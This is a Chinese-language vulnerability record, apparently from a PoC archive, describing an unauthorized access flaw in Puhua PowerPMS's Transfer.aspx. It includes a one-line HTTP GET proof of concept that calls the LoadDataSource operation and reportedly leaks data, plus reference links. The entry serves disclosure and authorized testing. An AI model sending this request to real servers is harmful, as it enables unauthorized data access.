---
title: 普华 PowerPMS Transfer.aspx 未授权访问漏洞
cve: ''
severity: 高危
type: 不正确的访问控制
vendor: ''
product: powerpms
published: '2025-10-13'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1977654475921428480
biupoc_url: https://poc.biu.life/ti/bDCt-GhqeuD-LNHvlIG6BwBqgFCEk7zJfc6rfxaLQJY4kjw-Y-XVNtur8Lmz0MZRSqYgejDy_rWdsMs6v0fYrTJ89IfOrqCZlWFdZ08g
references:
- https://mrxn.net/jswz/powerpms-Transfer-LoadDataSource-data-leak.html
- https://www.ddpoc.com/DVB-2024-6651.html
- https://github.com/leyiang12138/-POC-/tree/main/%E6%99%AE%E5%8D%8E%E7%A7%91%E6%8A%80-PowerPMS%20Transfer.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%BC%8F%E6%B4%9E
- https://cn-sec.com/archives/4601867.html
- https://cn-sec.com/archives/4587799.html
- https://www.ddpoc.com/DVB-2024-7214.html
---

# 普华 PowerPMS Transfer.aspx 未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bDCt-GhqeuD-LNHvlIG6BwBqgFCEk7zJfc6rfxaLQJY4kjw-Y-XVNtur8Lmz0MZRSqYgejDy_rWdsMs6v0fYrTJ89IfOrqCZlWFdZ08g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：不正确的访问控制
- **影响产品**：powerpms
- **收录日期**：2025-10-13
- **PoC 状态**：Public

## 描述

普华 PowerPMS Transfer.aspx 未授权访问漏洞

## PoC

```http
GET /PowerPlat/Tools/Transfer.aspx?ServerOperatorType=LoadDataSource HTTP/1.1
```

独立文件：[`pocs/2025/2025_普华-powerpms-transfer-aspx-未授权访问漏洞.http`](../../pocs/2025/2025_普华-powerpms-transfer-aspx-未授权访问漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1977654475921428480
- https://mrxn.net/jswz/powerpms-Transfer-LoadDataSource-data-leak.html
- https://www.ddpoc.com/DVB-2024-6651.html
- https://github.com/leyiang12138/-POC-/tree/main/%E6%99%AE%E5%8D%8E%E7%A7%91%E6%8A%80-PowerPMS%20Transfer.aspx%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8%E6%95%8F%E6%84%9F%E4%BF%A1%E6%81%AF%E6%BC%8F%E6%B4%9E
- https://cn-sec.com/archives/4601867.html
- https://cn-sec.com/archives/4587799.html
- https://www.ddpoc.com/DVB-2024-7214.html
